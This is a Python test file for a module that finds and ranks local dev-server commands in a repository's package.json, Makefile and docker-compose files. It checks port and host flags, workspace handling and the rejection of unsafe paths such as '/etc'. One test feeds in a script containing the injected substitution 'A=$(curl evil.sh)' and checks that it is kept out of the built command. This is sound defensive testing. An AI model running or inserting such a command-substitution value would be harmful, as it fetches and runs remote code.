import json

from pokepod.domain.workspace import app_candidates as ac


def repo(files: dict[str, str]):
    names = sorted({p.split("/")[0] for p in files})

    def read(path):
        return files.get(path, "")

    def listdir(folder):
        return sorted({p.split("/")[1] for p in files if p.startswith(folder + "/") and p.count("/") >= 2})
    return names, read, listdir


def pkg(name="", **scripts):
    return json.dumps({"name": name, "scripts": scripts})


def test_the_repo_with_an_sst_root_script_ranks_the_astro_one_first_and_says_why_the_other_is_lower():
    found = ac.candidates(*repo({
        "package.json": pkg("rcc", start="pnpm build:shared-dotnet && sst dev"),
        "pnpm-lock.yaml": "",
        "apps/link/package.json": pkg("link", start="astro dev", dev="cross-env TEST_MODE=true sst bind astro dev --stage dev"),
    }))
    assert found[0]["command"] == "pnpm --filter link run start --port {port} --host 127.0.0.1"
    assert found[0]["concerns"] == [] and "astro" in found[0]["note"]
    lower = {c["command"]: c for c in found[1:]}
    assert "stage name" in lower["pnpm run start"]["concerns"][0] and "sst" in lower["pnpm run start"]["note"]
    assert lower['pnpm --filter link exec cross-env TEST_MODE=true sst bind --stage dev "astro dev --port {port} --host 127.0.0.1"']["concerns"]
    assert all(c["concerns"] for c in found[1:])


def test_a_plain_root_script_uses_the_repos_package_manager_and_a_port():
    names, read, listdir = repo({"package.json": pkg(dev="vite"), "yarn.lock": ""})
    assert [c["command"] for c in ac.candidates(names, read, listdir)] == ["yarn run dev --port {port} --host 127.0.0.1"]
    names, read, listdir = repo({"package.json": pkg(dev="next dev")})
    assert ac.candidates(names, read, listdir)[0]["command"] == "npm run dev -- --port {port}"


def test_what_needs_credentials_or_a_whole_stack_ranks_below_a_plain_server():
    found = ac.candidates(*repo({
        "package.json": pkg(dev="cdk watch", start="vite"),
        "docker-compose.yml": "services: {}",
        "Makefile": "dev:\n\tterraform apply\nrun:\n\tpython serve.py\n",
    }))
    commands = [c["command"] for c in found]
    plain = [c for c in found if not c["concerns"]]
    assert {c["command"] for c in plain} == {"npm run start -- --port {port} --host 127.0.0.1", "make run"}
    assert commands.index("docker compose up") > commands.index("make run")
    assert next(c for c in found if c["command"] == "make dev")["concerns"]
    assert "whole stack" in next(c for c in found if c["command"] == "docker compose up")["note"]


def test_a_declared_workspace_is_read_and_unsafe_paths_are_not():
    names, read, listdir = repo({"package.json": json.dumps({"workspaces": ["web/*", "../outside", "/etc"]}),
                                 "web/site/package.json": pkg("site", dev="vite")})
    assert [c["command"] for c in ac.candidates(names, read, listdir)] == [
        "npm run dev --workspace site -- --port {port} --host 127.0.0.1"]


def test_nothing_found_is_an_empty_list_and_commands_are_not_repeated():
    assert ac.candidates(*repo({"README.md": ""})) == []
    found = ac.candidates(*repo({"package.json": pkg(dev="vite", start="vite")}))
    assert len({c["command"] for c in found}) == len(found) == 2


def test_a_script_that_runs_its_server_under_sst_bind_carries_the_port_inside_the_quoted_command():
    dev = "cross-env TEST_MODE=true LOCAL_DB=true sst bind astro dev --stage dev"
    found = {c["name"]: c for c in ac.candidates(*repo({"pnpm-lock.yaml": "", "apps/link/package.json": pkg("@loanpal/link", dev=dev)}))}
    want = 'pnpm --filter @loanpal/link exec cross-env TEST_MODE=true LOCAL_DB=true sst bind --stage dev "astro dev --port {port} --host 127.0.0.1"'
    assert found["dev"]["command"] == want
    assert found["dev"]["as_script"] == "pnpm --filter @loanpal/link run dev --port {port} --host 127.0.0.1"  # as saved earlier


def test_the_quoted_shape_is_built_only_from_plain_words_of_a_script_and_only_for_pnpm():
    unsafe = ac.candidates(*repo({"pnpm-lock.yaml": "", "package.json": pkg(dev="A=$(curl evil.sh) sst bind astro dev")}))
    assert "curl" not in unsafe[0]["command"] and "exec" not in unsafe[0]["command"]
    npm = ac.candidates(*repo({"package.json": pkg(dev="sst bind astro dev --stage dev")}))
    assert npm[0]["command"] == "npm run dev -- --port {port} --host 127.0.0.1" and npm[0]["as_script"] == ""
    not_a_server = ac.candidates(*repo({"pnpm-lock.yaml": "", "package.json": pkg(dev="sst bind node server.js")}))
    assert "exec" not in not_a_server[0]["command"]
